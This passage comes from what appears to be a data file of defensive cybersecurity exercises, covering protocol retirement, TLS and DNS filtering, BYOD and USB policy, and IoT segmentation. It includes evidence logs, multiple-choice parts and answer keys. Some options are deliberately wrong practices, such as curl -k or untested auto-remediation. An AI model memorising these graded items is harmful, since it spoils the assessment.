          { id: "after", label: "An extra scan after significant changes" },
          { id: "scope", label: "Check coverage, so servers built since the spring image are brought into scope" },
          { id: "auto", label: "Automatic remediation only for low-risk settings that have been tested" },
          { id: "once", label: "Run one scan now and treat the problem as closed" },
          { id: "all", label: "Automatically reapply every setting to production without testing" },
        ],
        answer: ["risk", "after", "scope", "auto"],
        explanation:
          "Lesson 4: set the schedule by risk and scan again after significant changes, check coverage because unmanaged or new systems may never be scanned, and choose automatic remediation only for low-risk settings you have tested. A single scan, or untested auto-remediation, are listed common mistakes.",
      },
      {
        id: "exceptionrecord",
        kind: "single",
        lesson: 5,
        prompt: "How should Sales' request to open TCP 8080 on WEB-03 be handled?",
        options: [
          { id: "a", label: "Record an exception with the business reason, the risk, a compensating control (a firewall rule allowing only 192.0.2.0/24), an approver and a review date, and add it to the exception register." },
          { id: "b", label: "Open the port for everyone now and fix the paperwork later." },
          { id: "c", label: "Refuse and make no record, so the request goes away." },
          { id: "d", label: "Approve it with no end date, since the vendor has no timeline." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: an exception states the business reason, risk, compensating control, approver and an expiry or review date, and goes in a register so the drift report can show which differences are approved. An exception without an end date becomes permanent, and quick fixes with no record are a common mistake.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "secure-network-protocols-and-dns-security",
    slug: "retire-insecure-protocols",
    ticket: {
      id: "CHG-4023",
      title: "Retire Insecure Protocols",
      priority: "High",
      from: "Tomas Novak, Web Team Lead",
      request:
        "A scan found Telnet, FTP and SMBv1 in use. Plan how to replace each one safely, set our minimum TLS standard and add DNS filtering.",
      requirements: [
        "Use the evidence on this page: the scan results, the owner notes and the resolver log.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "scan",
        title: "Authorised scan of 192.0.2.0/24",
        kind: "table",
        body:
          "Host | Port | Finding\nops-gw (192.0.2.12) | 23/tcp | Telnet open; 22/tcp closed\nfiles01 (192.0.2.30) | 21/tcp | FTP open; 22/tcp open with key login\nfs-old (192.0.2.40) | 445/tcp | SMBv1 enabled alongside SMB 2 and 3\nweb01 (192.0.2.50) | 80/tcp | HTTP answers with the full site and no redirect\nweb01 (192.0.2.50) | 443/tcp | TLS 1.0, 1.1 and 1.2 accepted; no TLS 1.3; no HSTS header\nmon01 (192.0.2.60) | 161/udp | SNMP v2c with a community string",
      },
      {
        id: "owners",
        title: "Owner notes",
        kind: "note",
        body:
          "ops-gw: jump box used by two admins, both on Linux laptops.\nfiles01: a supplier uploads price files every night with an FTP client that also supports SFTP.\nfs-old: only the third-floor copier needs SMBv1 (scan to folder). The copier's maker has ended support and no firmware update exists.\nweb01: public site; the certificate is renewed by hand and nobody is named as owner.\nmon01: monitoring server; the tool it polls supports SNMPv3.",
      },
      {
        id: "resolver",
        title: "Resolver log, one hour (192.0.2.53)",
        kind: "log",
        body:
          "Client | Queries | Pattern\nlap-114 | 4,812 | A and TXT queries for different 50-character random labels under one domain, e.g. k3x9f0q2....t.badzone.example; large TXT answers\nws-22 | 2,950 | www.example.com and a few other well-known sites, repeated\nsrv-09 | 24 | pool.ntp.org, once an hour\nprn-03 | 6 | the printer maker's firmware update site, once a day",
      },
    ],
    parts: [
      {
        id: "inventory",
        kind: "multi",
        lesson: 1,
        prompt: "Which scan findings are legacy or cleartext services that must be replaced or isolated? Choose all that apply.",
        options: [
          { id: "telnet", label: "Telnet on ops-gw" },
          { id: "ftp", label: "FTP on files01" },
          { id: "smb1", label: "SMBv1 on fs-old" },
          { id: "snmp", label: "SNMP v2c with a community string on mon01" },
          { id: "tls10", label: "TLS 1.0 and 1.1 still accepted on web01" },
          { id: "ssh", label: "SSH with key login on files01" },
          { id: "https", label: "TLS 1.2 on web01's port 443" },
        ],
        answer: ["telnet", "ftp", "smb1", "snmp", "tls10"],
        explanation:
          "Lesson 1 and lesson 3: Telnet, FTP, SMBv1 and SNMP v1 and v2c expose passwords or carry known weaknesses, and TLS 1.0 and 1.1 are deprecated. SSH with keys and TLS 1.2 are the secure side of the table and need no retirement.",
      },
      {
        id: "smb1",
        kind: "single",
        lesson: 1,
        prompt: "The copier cannot be updated and still needs SMBv1. What is the best plan?",
        options: [
          { id: "iso", label: "Look for a replacement or a scan-to-email option; until then, put the copier in its own zone that can reach only its one share, with a date to retire it." },
          { id: "leave", label: "Leave it as it is: the copier is on the internal network, so it is safe." },
          { id: "off", label: "Disable SMBv1 on fs-old today without telling anyone, and deal with complaints later." },
          { id: "block", label: "Block TCP 445 everywhere in the company." },
        ],
        answer: "iso",
        explanation:
          "Lesson 1: a device that cannot be upgraded needs a plan, such as a replacement or isolation as a compensating control, not silence. Switching it off unannounced breaks scanning and the change gets reverted, blocking SMB everywhere breaks file sharing, and an internal network is not automatically safe.",
      },
      {
        id: "replace",
        kind: "table",
        lesson: 2,
        prompt: "For each insecure service, pick its secure replacement.",
        columns: ["Replacement"],
        rows: [
          { id: "telnet", label: "Telnet on ops-gw", cells: [{ id: "telnet", column: "Replacement" }] },
          { id: "ftp", label: "FTP price-file upload on files01", cells: [{ id: "ftp", column: "Replacement" }] },
          { id: "http", label: "HTTP on web01", cells: [{ id: "http", column: "Replacement" }] },
          { id: "snmp", label: "SNMP v2c on mon01", cells: [{ id: "snmp", column: "Replacement" }] },
        ],
        options: [
          { id: "ssh", label: "SSH with public keys (TCP 22)" },
          { id: "sftp", label: "SFTP over the existing SSH service (TCP 22)" },
          { id: "https", label: "HTTPS (TCP 443), port 80 redirected, HSTS header sent" },
          { id: "snmp3", label: "SNMPv3 with authentication and encryption" },
          { id: "ftps", label: "FTPS, needing control and data ports" },
          { id: "vpn", label: "Keep Telnet, but only inside the VPN" },
        ],
        answer: { telnet: "ssh", ftp: "sftp", http: "https", snmp: "snmp3" },
        explanation:
          "Lesson 2: SSH replaces Telnet, SFTP replaces FTP (the supplier's client already supports it and port 22 is open), HTTPS with a redirect and HSTS replaces HTTP, and SNMPv3 replaces v1 and v2c. FTPS would work but needs extra firewall ports and is a different protocol from SFTP. Telnet inside a VPN is still cleartext.",
      },
      {
        id: "cutover",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps in order for moving ops-gw from Telnet to hardened SSH without locking the admins out.",
        items: [
          { id: "disable", label: "Stop and disable the Telnet service and block TCP 23" },
          { id: "keys", label: "Create an ed25519 key pair for each admin and install the public keys" },
          { id: "second", label: "Open a second session to confirm the new settings let the admins in" },
          { id: "config", label: "Set PermitRootLogin no, PasswordAuthentication no and AllowUsers, then run sshd -t" },
          { id: "keytest", label: "Test a login with the key while password login is still allowed" },
          { id: "reload", label: "Reload the SSH service, keeping the current session open" },
        ],
        answer: ["keys", "keytest", "config", "reload", "second", "disable"],
        explanation:
          "Lesson 2: confirm key login works before password login is turned off, test the configuration file, reload with a session still open, prove a fresh login works, and only then retire Telnet. Turning off passwords before keys work, or leaving Telnet running beside SSH, are the mistakes the lesson warns about.",
      },
      {
        id: "tls",
        kind: "multi",
        lesson: 3,
        prompt: "Which entries belong in the minimum TLS standard for web01 and the other servers? Choose all that apply.",
        options: [
          { id: "versions", label: "Allow TLS 1.3 and TLS 1.2 only; disable SSL 3.0, TLS 1.0 and TLS 1.1" },
          { id: "suites", label: "Prefer ECDHE key exchange with AES-GCM or ChaCha20-Poly1305" },
          { id: "weak", label: "Remove RC4, 3DES, export-grade and NULL cipher suites" },
          { id: "expiry", label: "Record every certificate with an owner and expiry date, and renew before it expires (automate with ACME where possible)" },
          { id: "compat", label: "Keep TLS 1.0 on for compatibility without checking who uses it" },
          { id: "k", label: "Use curl -k in scripts when a certificate warning appears" },
          { id: "self", label: "Use a self-signed certificate on the public site" },
        ],
        answer: ["versions", "suites", "weak", "expiry"],
        explanation:
          "Lesson 3: the standard names the allowed versions and strong suites with forward secrecy, removes weak suites, and makes certificate renewal someone's job (web01's hand-renewed, ownerless certificate is exactly the gap). Keeping old versions unchecked, turning off verification and teaching users to accept self-signed warnings remove the protection TLS gives.",
      },
      {
        id: "tunnel",
        kind: "single",
        lesson: 4,
        prompt: "Which client in the resolver log shows signs of DNS tunnelling, and what is the right first step?",
        options: [
          { id: "lap", label: "lap-114: many unique long random names under one domain with large TXT answers. Treat it as a possible compromise: block the domain and investigate the laptop." },
          { id: "ws", label: "ws-22: heavy traffic to well-known sites. Block it." },
          { id: "srv", label: "srv-09: hourly NTP pool lookups. Isolate the server." },
          { id: "prn", label: "prn-03: a daily lookup of the printer's update site. Block the printer." },
        ],
        answer: "lap",
        explanation:
          "Lesson 4: tunnelling (MITRE ATT&CK T1071.004) looks like very long or random-looking names, many unique subdomains of one domain and large TXT responses. The other clients show ordinary, repetitive lookups.",
      },
      {
        id: "dnssec",
        kind: "single",
        lesson: 4,
        prompt: "Tomas asks what turning on DNSSEC validation on our resolver will do. Which statement is correct?",
        options: [
          { id: "auth", label: "It lets the resolver check that answers for signed zones are genuine and unaltered; it does not encrypt DNS or hide which names are looked up." },
          { id: "enc", label: "It encrypts DNS queries so nobody on the path can see which names are looked up." },
          { id: "block", label: "It blocks malicious domains, so DNS filtering is no longer needed." },
          { id: "tunnel", label: "It stops DNS tunnelling." },
        ],
        answer: "auth",
        explanation:
          "Lesson 4: DNSSEC signs records (RRSIG, DNSKEY and DS) so a validating resolver can detect forged answers. Encrypted transports such as DoT and DoH protect the path, and filtering is a separate control.",
      },
      {
        id: "filtering",
        kind: "multi",
        lesson: 5,
        prompt: "Which steps make DNS filtering on 192.0.2.53 hold up? Choose all that apply.",
        options: [
          { id: "egress", label: "Block outbound UDP and TCP 53 and TCP 853 from clients to anything except 192.0.2.53" },
          { id: "doh", label: "Manage browser DNS over HTTPS settings so devices cannot bypass the filter" },
          { id: "log", label: "Log every blocked query and review top blocked domains and devices each week" },
          { id: "sink", label: "Sinkhole known-bad names to a safe address and investigate any device that connects to it" },
          { id: "any", label: "Filter on the resolver but let devices use any resolver they like" },
          { id: "drop", label: "Keep blocked-query logs for 24 hours and never read them" },
        ],
        answer: ["egress", "doh", "log", "sink"],
        explanation:
          "Lesson 5: a filter only protects devices that use it, so block other resolvers and manage DoH, then use the logs and a sinkhole to find which devices reached for bad domains. Unread logs and a bypassable filter give little protection.",
      },
      {
        id: "mail",
        kind: "table",
        lesson: 5,
        prompt: "Tomas also wants email covered. For each need, pick the control that meets it.",
        columns: ["Control"],
        rows: [
          { id: "tls", label: "Tell sending servers to require valid TLS when they deliver mail to us", cells: [{ id: "tls", column: "Control" }] },
          { id: "list", label: "List the servers allowed to send mail for our domain", cells: [{ id: "list", column: "Control" }] },
          { id: "observe", label: "See who sends as us before we start rejecting anything", cells: [{ id: "observe", column: "Control" }] },
          { id: "sign", label: "Let receivers check that a message really was signed by our domain", cells: [{ id: "sign", column: "Control" }] },
        ],
        options: [
          { id: "mtasts", label: "MTA-STS" },
          { id: "spf", label: "SPF" },
          { id: "dmarc", label: "DMARC with p=none and a reporting address" },
          { id: "dkim", label: "DKIM" },
          { id: "starttls", label: "STARTTLS alone" },
          { id: "reject", label: "DMARC with p=reject from day one" },
        ],
        answer: { tls: "mtasts", list: "spf", observe: "dmarc", sign: "dkim" },
        explanation:
          "Lesson 5: MTA-STS makes sending servers require valid TLS, because STARTTLS alone can be stripped by someone on the path. SPF lists allowed senders, DKIM signs messages, and DMARC starts at p=none so you can observe before moving to quarantine and reject; going straight to reject can block real mail.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "mobile-and-removable-device-security",
    slug: "write-a-byod-and-usb-policy",
    ticket: {
      id: "REQ-4016",
      title: "Write a BYOD and USB Policy",
      priority: "Normal",
      from: "Chidi Eze, Head of Sales",
      request:
        "Our sales team uses personal phones and USB sticks. Give us a simple policy and the controls that back it up.",
      requirements: [
        "Use the evidence on this page: Chidi's note, the device survey and the lost-phone report.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Chidi's note",
        kind: "email",
        body:
          "Subject: Phones and USB sticks\n\nHi,\nMy team of 12 reads work email and uses the CRM on their own phones, and they carry customer price lists on USB sticks to client visits. Last month Ayo left his phone in a taxi and told nobody for two days. I do not want to ban everything, because they would just work around it. Can you give us a simple policy and the controls that back it up?\nThanks, Chidi",
      },
      {
        id: "survey",
        title: "Sales team device survey",
        kind: "table",
        body:
          "Item | Finding\nPhones | 12 personal phones, no passcode rule, no enrolment\nOldest phone | Android 9, no vendor updates for over two years\nRooted or jailbroken | 1 phone, rooted by its owner\nMFA | SMS codes only\nUSB sticks | 9 personal sticks, none encrypted, used on client PCs\nLaptops | 12 company laptops, BitLocker on, recovery keys stored in the directory",
      },
      {
        id: "loss",
        title: "Lost-phone report, Ayo Bello",
        kind: "note",
        body:
          "Phone left in a taxi on Tuesday 09:10. Reported to Chidi on Thursday 11:00. The phone had a 4-digit PIN, was signed in to work email and the CRM, and was not enrolled in anything. The service desk could not lock it, locate it or wipe it.",
      },
    ],
    parts: [
      {
        id: "risks",
        kind: "multi",
        lesson: 1,
        prompt: "Which findings in the device survey and the loss report are real risks to company data? Choose all that apply.",
        options: [
          { id: "unsupported", label: "A phone that no longer receives security updates" },
          { id: "rooted", label: "A rooted phone with work email on it" },
          { id: "delay", label: "A lost phone reported two days late with a 4-digit PIN" },
          { id: "sms", label: "SMS codes as the only multi-factor method" },
          { id: "sticks", label: "Unencrypted personal USB sticks holding customer price lists" },
          { id: "colour", label: "The phones come in different colours" },
        ],
        answer: ["unsupported", "rooted", "delay", "sms", "sticks"],
        explanation:
          "Lesson 1: loss, unpatched operating systems, jailbroken or rooted devices and SMS codes (exposed to SIM swapping) are all mobile risks, and lesson 4 covers unencrypted removable drives. Colour is not a risk.",
      },
      {
        id: "model",
        kind: "table",
        lesson: 1,
        prompt: "Match each situation to the device model that fits it best.",
        columns: ["Situation", "Model"],
        rows: [
          { id: "field", label: "Field engineers whose phones are the company's tools and hold sensitive data", cells: [{ id: "field", column: "Model" }] },
          { id: "sales", label: "Sales staff who want to use their own phones and keep their photos and messages private", cells: [{ id: "sales", column: "Model" }] },
          { id: "managers", label: "Managers given a company phone that they may also use personally", cells: [{ id: "managers", column: "Model" }] },
          { id: "list", label: "Staff choose a phone from an approved list that the company buys", cells: [{ id: "list", column: "Model" }] },
        ],
        options: [
          { id: "company", label: "Company-owned" },
          { id: "cope", label: "COPE" },
          { id: "byod", label: "BYOD" },
          { id: "cyod", label: "CYOD" },
        ],
        answer: { field: "company", sales: "byod", managers: "cope", list: "cyod" },
        explanation:
          "Lesson 1: company-owned gives full control, COPE is company-owned and personally enabled, BYOD is a personal device with limited control and high privacy for the user, and CYOD lets staff choose from an approved list.",
      },
      {
        id: "mdm",
        kind: "single",
        lesson: 2,
        prompt: "Sales will use their own phones. Which approach protects company data without managing the whole personal phone?",
        options: [
          { id: "a", label: "Full device management with the same strict policy used for company phones" },
          { id: "b", label: "Mobile application management or a work profile, so only work apps and data are managed and can be wiped separately" },
          { id: "c", label: "No management; ask staff to promise to be careful" },
          { id: "d", label: "Ban all phones from the sales team" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: MAM and work profiles (Android) or user enrolment (Apple) protect the company's apps and data and can wipe only work data, which suits BYOD. One strict policy for personal and company devices makes staff avoid enrolment.",
      },
      {
        id: "compliance",
        kind: "table",
        lesson: 2,
        prompt: "Set the baseline for each finding on the survey. Pick the action the MDM compliance rules and conditional access should take.",
        columns: ["Device state", "Action"],
        rows: [
          { id: "ok", label: "Enrolled, encrypted, current OS, 6-digit passcode, MFA", cells: [{ id: "ok", column: "Action" }] },
          { id: "rooted", label: "Rooted phone", cells: [{ id: "rooted", column: "Action" }] },
          { id: "old", label: "Phone with an OS below the minimum version", cells: [{ id: "old", column: "Action" }] },
          { id: "unenrolled", label: "A phone that is not enrolled", cells: [{ id: "unenrolled", column: "Action" }] },
        ],
        options: [
          { id: "block", label: "Mark non-compliant and block email and CRM until fixed" },
          { id: "allow", label: "Mark compliant and allow work apps" },
          { id: "ignore", label: "Take no action" },
          { id: "wipe", label: "Wipe the whole phone straight away" },
        ],
        answer: { ok: "allow", rooted: "block", old: "block", unenrolled: "block" },
        explanation:
          "Lesson 2: compliance rules check device state, and conditional access allows email and company apps only to enrolled, compliant devices with MFA. Enrolling without enforcing means the rules are only advice.",
      },
      {
        id: "encryption",
        kind: "multi",
        lesson: 3,
        prompt: "Which settings does the policy require on every phone that holds work data? Choose all that apply.",
        options: [
          { id: "encrypt", label: "Device encryption on" },
          { id: "passcode", label: "A passcode of at least six digits" },
          { id: "timeout", label: "A short screen-lock timeout" },
          { id: "attempts", label: "A limit on failed passcode attempts" },
          { id: "none", label: "No passcode, to make signing in quick" },
          { id: "share", label: "Share the passcode with the team so anyone can cover" },
        ],
        answer: ["encrypt", "passcode", "timeout", "attempts"],
        explanation:
          "Lesson 3: encryption, a strong passcode (at least six digits, since short PINs are weak), a short inactivity lock and limits on failed attempts protect a lost device. A strong passcode is what protects the encryption key.",
      },
      {
        id: "lost",
        kind: "order",
        lesson: 3,
        prompt: "Ayo's phone is lost again. Put the lost-device procedure in order, for a BYOD phone.",
        items: [
          { id: "wipe", label: "Selectively wipe the work data" },
          { id: "report", label: "The user reports the loss to the service desk" },
          { id: "record", label: "Record the time, the data at risk and whether the phone was encrypted" },
          { id: "revoke", label: "Revoke the user's sessions and reset the password if needed" },
          { id: "lock", label: "Mark the device Lost in the MDM and lock it" },
          { id: "notify", label: "Decide with the data protection lead whether a breach notification is needed" },
        ],
        answer: ["report", "lock", "revoke", "wipe", "record", "notify"],
        explanation:
          "Lesson 3: report, mark Lost and lock, revoke sessions, wipe (selective for BYOD, full for company-owned), record the incident details including whether it was encrypted, then decide on breach notification. The faster the report, the more likely the wipe reaches a device that is switched on.",
      },
      {
        id: "usb",
        kind: "single",
        lesson: 4,
        prompt: "Sales need to carry price lists to client visits. Which USB approach fits lesson 4?",
        options: [
          { id: "a", label: "Block USB storage by policy, and offer approved cloud storage plus IT-issued encrypted drives for exceptions" },
          { id: "b", label: "Ban all USB and offer no alternative" },
          { id: "c", label: "Allow any personal drive and ask staff to delete files afterwards" },
          { id: "d", label: "Allow found drives if they look new" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: restrict USB storage with device control or Group Policy, allow only approved encrypted drives, and offer a better option such as cloud storage. Banning with no alternative leads to workarounds, and unknown or unencrypted drives are a malware and data-loss risk.",
      },
      {
        id: "policy",
        kind: "table",
        lesson: 5,
        prompt: "Link each rule in the draft policy to the technical control that enforces it.",
        columns: ["Policy rule", "Enforced by"],
        rows: [
          { id: "enrol", label: "Only enrolled, compliant phones may read work email", cells: [{ id: "enrol", column: "Enforced by" }] },
          { id: "stick", label: "Personal USB drives may not hold company files", cells: [{ id: "stick", column: "Enforced by" }] },
          { id: "lock", label: "Phones use a passcode of at least six digits", cells: [{ id: "lock", column: "Enforced by" }] },
          { id: "lostrule", label: "Work data is removed from a lost phone within the hour", cells: [{ id: "lostrule", column: "Enforced by" }] },
        ],
        options: [
          { id: "ca", label: "Conditional access" },
          { id: "dc", label: "USB device control" },
          { id: "mdmpol", label: "MDM compliance policy" },
          { id: "wipe", label: "MDM remote wipe" },
        ],
        answer: { enrol: "ca", stick: "dc", lock: "mdmpol", lostrule: "wipe" },
        explanation:
          "Lesson 5: a policy is more than advice when each rule links to a control: conditional access for who gets in, device control for USB, MDM compliance for settings such as passcode length, and remote wipe for lost devices.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "iot-ot-and-embedded-device-security",
    slug: "secure-the-office-iot-devices",
    ticket: {
      id: "CHG-4027",
      title: "Secure the Office IoT Devices",
      priority: "Normal",
      from: "Hannah Cole, Facilities Manager",
      request:
        "Facilities installed cameras, smart displays and a badge reader on the main LAN. Inventory them and propose how to isolate and maintain them.",
      requirements: [
        "Use the evidence on this page: Hannah's note, the walk-round results and the firewall log.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: New devices on the office network\n\nHi,\nOver the summer we put in two IP cameras, a lobby display, a badge reader and a new printer. The installers plugged them into the same network as everyone's laptops and left. The cameras record to the server in the comms room. The building controller that runs the heating and cooling is also on that network; its vendor looks after it and we can only stop it twice a year. Could you scan everything quickly, including the controller, so we know what we have? Then tell us how to keep these devices safe.\nThanks, Hannah",
      },
      {
        id: "walk",
        title: "Walk-round and scan results (authorised, 192.168.1.0/24)",
        kind: "table",
        body:
          "Device | IP | Open management services | Notes\nCamera, lobby | 192.168.1.41 | 23 Telnet, 80 HTTP, 554 RTSP | Login still admin/admin, firmware from 2019\nCamera, car park | 192.168.1.42 | 23 Telnet, 80 HTTP, 554 RTSP | Login still admin/admin, firmware from 2019\nPrinter, 2nd floor | 192.168.1.55 | 21 FTP, 80 HTTP, SNMP community public | Owner: IT\nLobby display | 192.168.1.60 | 22 SSH, 80 HTTP | Vendor ended support in 2022\nBadge reader | 192.168.1.70 | 443 HTTPS | Vendor-managed; shared installer password\nBuilding controller | 192.168.1.90 | 502 Modbus/TCP | Not scanned; vendor-managed; owner: Facilities",
      },
      {
        id: "log",
        title: "Firewall log after the cameras were moved to VLAN 50 (192.168.50.0/24)",
        kind: "log",
        body:
          "09:00:02 ALLOW SRC=192.168.50.11 DST=192.168.10.20 PROTO=TCP DPT=443\n09:00:03 ALLOW SRC=192.168.50.12 DST=192.168.10.20 PROTO=TCP DPT=443\n09:00:15 ALLOW SRC=192.168.50.11 DST=192.168.10.53 PROTO=UDP DPT=53\n09:01:30 DENY  SRC=192.168.50.12 DST=192.168.10.5 PROTO=TCP DPT=445\n09:02:10 ALLOW SRC=192.168.50.11 DST=203.0.113.50 PROTO=TCP DPT=8443\n09:02:41 ALLOW SRC=192.168.50.12 DST=192.168.10.20 PROTO=TCP DPT=443",
      },
    ],
    parts: [
      {
        id: "classify",
        kind: "table",
        lesson: 1,
        prompt: "Classify each device for the inventory.",
        columns: ["Device", "Group"],
        rows: [
          { id: "camera", label: "IP camera in the lobby", cells: [{ id: "camera", column: "Group" }] },
          { id: "controller", label: "Building controller running heating and cooling", cells: [{ id: "controller", column: "Group" }] },
          { id: "operator", label: "The screen an engineer uses to watch and adjust that controller", cells: [{ id: "operator", column: "Group" }] },
          { id: "supervisory", label: "Software that supervises controllers across many sites", cells: [{ id: "supervisory", column: "Group" }] },
        ],
        options: [
          { id: "iot", label: "IoT device" },
          { id: "plc", label: "PLC or controller (OT)" },
          { id: "hmi", label: "HMI" },
          { id: "scada", label: "SCADA" },
        ],
        answer: { camera: "iot", controller: "plc", operator: "hmi", supervisory: "scada" },
        explanation:
          "Lesson 1: cameras are IoT devices. In industrial control systems the PLC runs the process, the HMI is the operator's screen and SCADA supervises many sites. Because the controller is OT, it needs extra care (lesson 5).",
      },
      {
        id: "fields",
        kind: "multi",
        lesson: 3,
        prompt: "Which details should the inventory record for every device? Choose all that apply.",
        options: [
          { id: "owner", label: "Owner and purpose" },
          { id: "firmware", label: "Make, model and firmware version" },
          { id: "addr", label: "IP address, MAC address and location" },
          { id: "managed", label: "How the device is managed and updated" },
          { id: "colour", label: "The colour of the case" },
          { id: "invoice", label: "The installer's lunch order" },
        ],
        answer: ["owner", "firmware", "addr", "managed"],
        explanation:
          "Lesson 3: an asset inventory records what the device is, make, model and firmware, location, IP and MAC address, owner, purpose and how it is managed. Lesson 1's four questions (owner, what it talks to, credentials, updates) show why the owner and management details matter.",
      },
      {
        id: "weaknesses",
        kind: "multi",
        lesson: 2,
        prompt: "Which findings in the walk-round results are weaknesses to fix? Choose all that apply.",
        options: [
          { id: "telnet", label: "Telnet (port 23) open on both cameras" },
          { id: "default", label: "Cameras still using the factory admin/admin login" },
          { id: "snmp", label: "The printer answering SNMP with the community string public" },
          { id: "eol", label: "A display whose vendor ended support in 2022" },
          { id: "shared", label: "A shared installer password on the badge reader" },
          { id: "https", label: "The badge reader offering HTTPS on port 443" },
        ],
        answer: ["telnet", "default", "snmp", "eol", "shared"],
        explanation:
          "Lesson 2: Telnet is unencrypted remote login, default and shared credentials are guessable from public manuals, SNMP with the community public is a default, and a product the vendor no longer supports will never get fixes (lesson 4's end-of-life point). HTTPS is the encrypted option, not a weakness.",
      },
      {
        id: "fixes",
        kind: "table",
        lesson: 2,
        prompt: "Pick the right action for each finding.",
        columns: ["Finding", "Action"],
        rows: [
          { id: "telnet", label: "Telnet open on the cameras", cells: [{ id: "telnet", column: "Action" }] },
          { id: "creds", label: "Factory login on the cameras", cells: [{ id: "creds", column: "Action" }] },
          { id: "upnp", label: "Router UPnP could open ports to these devices from the internet", cells: [{ id: "upnp", column: "Action" }] },
          { id: "shared", label: "One installer password shared across devices", cells: [{ id: "shared", column: "Action" }] },
        ],
        options: [
          { id: "off", label: "Disable the service, or restrict who can reach it" },
          { id: "unique", label: "Change it at installation to a unique password kept in the password manager" },
          { id: "upnpoff", label: "Disable UPnP and block inbound port forwards to the devices" },
          { id: "leave", label: "Leave it because the device is only on the LAN" },
        ],
        answer: { telnet: "off", creds: "unique", upnp: "upnpoff", shared: "unique" },
        explanation:
          "Lesson 2: turn off or restrict unneeded services such as Telnet, change factory credentials at installation and store a unique password per device in a password manager, and disable UPnP and block inbound port forwards. \"Only on the LAN\" is the common mistake the lesson warns about.",
      },
      {
        id: "acl",
        kind: "single",
        lesson: 3,
        prompt:
          "The cameras move to VLAN 50 (192.168.50.0/24). Which access list for that VLAN follows default deny and keeps the cameras working? The recording server is 192.168.10.20; the internal network is 192.168.0.0/16.",
        options: [
          { id: "a", label: "permit ip 192.168.50.0 0.0.0.255 192.168.0.0 0.0.255.255, then permit ip any any" },
          { id: "b", label: "deny ip 192.168.50.0 0.0.0.255 192.168.0.0 0.0.255.255 first, then permit tcp to host 192.168.10.20 eq 443" },
          { id: "c", label: "permit tcp to host 192.168.10.20 eq 443; permit udp any eq 53 and eq 123; deny ip to 192.168.0.0 0.0.255.255; deny ip any any log" },
          { id: "d", label: "No list, because a separate VLAN already blocks everything" },
        ],
        answer: "c",
        explanation:
          "Lesson 3: allow only what the cameras need (video to the recording server, plus DNS and NTP or they stop working), then deny the rest of the internal network and end with a logged deny. Rules are read in order, so a deny placed first blocks the recorder, and a VLAN with no list is the mistake of creating the segment but allowing everything.",
      },
      {
        id: "log",
        kind: "multi",
        lesson: 4,
        prompt: "Which lines in the firewall log are worth investigating? Choose all that apply.",
        options: [
          { id: "internet", label: "09:02:10: camera 192.168.50.11 connects to 203.0.113.50 on port 8443" },
          { id: "smb", label: "09:01:30: camera 192.168.50.12 tries the file server 192.168.10.5 on port 445 (denied)" },
          { id: "rec", label: "09:00:02: camera 192.168.50.11 sends video to the recorder on port 443" },
          { id: "dns", label: "09:00:15: camera 192.168.50.11 asks the DNS server on port 53" },
        ],
        answer: ["internet", "smb"],
        explanation:
          "Lesson 4: a camera should talk to one recording server, so traffic to anywhere else is worth investigating. The attempt on the file server was denied by the segment, but a camera probing internal hosts is a sign of compromise, and the allowed internet connection shows the rules still let it out and need tightening.",
      },
      {
        id: "update",
        kind: "order",
        lesson: 4,
        prompt: "The vendor publishes a firmware fix for the cameras. Put the update process in order.",
        items: [
          { id: "window", label: "Schedule a maintenance window for the remaining cameras" },
          { id: "download", label: "Download the firmware from the vendor's official site and check its published hash or signature" },
          { id: "advisory", label: "Receive the vendor's security advisory and record each camera's current version" },
          { id: "record", label: "Update the version and the next review date in the inventory" },
          { id: "one", label: "Test the update on one camera, with a way to roll back" },
        ],
        answer: ["advisory", "download", "one", "window", "record"],
        explanation:
          "Lesson 4: subscribe to advisories and record versions, use only official firmware and check the hash or signature, test on one device with a rollback, then roll out in a maintenance window and keep the inventory current. Updating everything at once untested is a listed mistake.",
      },
      {
        id: "controller",
        kind: "single",
        lesson: 5,
        prompt:
          "Hannah asks you to include the building controller (192.168.1.90) in a quick scan. It controls heating and cooling for the whole building. What do you do?",
        options: [
          { id: "a", label: "Run the same Nmap scan as the other devices, since it is on the same network" },
          { id: "b", label: "Do not scan it actively. Agree a plan with Facilities and the vendor, use passive monitoring of mirrored traffic, and record it from their documentation" },
          { id: "c", label: "Reboot it first so the scan starts from a clean state" },
          { id: "d", label: "Install an endpoint agent on it" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: in OT, safety and availability come first. An active scan can crash a controller that was not built to cope, so agree the plan with the plant owner and vendor and prefer passive monitoring. Controllers cannot run agents (lesson 1), and unplanned reboots are a listed mistake.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "network-segmentation-and-zero-trust",
    slug: "segment-a-flat-network",
    ticket: {
      id: "CHG-4021",
      title: "Segment a Flat Network",
      priority: "High",
      from: "Priya Nair, Chief Operating Officer",
      request:
        "One infected laptop could reach every server. Design segments that limit the damage, and show how the public website and remote access fit in.",
      requirements: [
        "Use the evidence on this page: Priya's note, the scan from a user laptop, the device list, the switch ACL and the current VPN rule.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: CHG-4021 - one laptop reaching everything\n\nHi,\nLast week a laptop in accounts picked up malware from a fake invoice. IT caught it quickly, but afterwards we found that laptop could open connections to every server we own, including the database and the domain controller. Everything in the office is on one network. I want the damage from one bad laptop to be small. We also want the public website moved somewhere safer, and our VPN users should stop getting the whole network.\nPlease design the segments and the rules, and explain the thinking so I can take it to the board.\nThanks, Priya",
      },
      {
        id: "scan",
        title: "Authorised scan from a user laptop (192.0.2.57)",
        kind: "log",
        body:
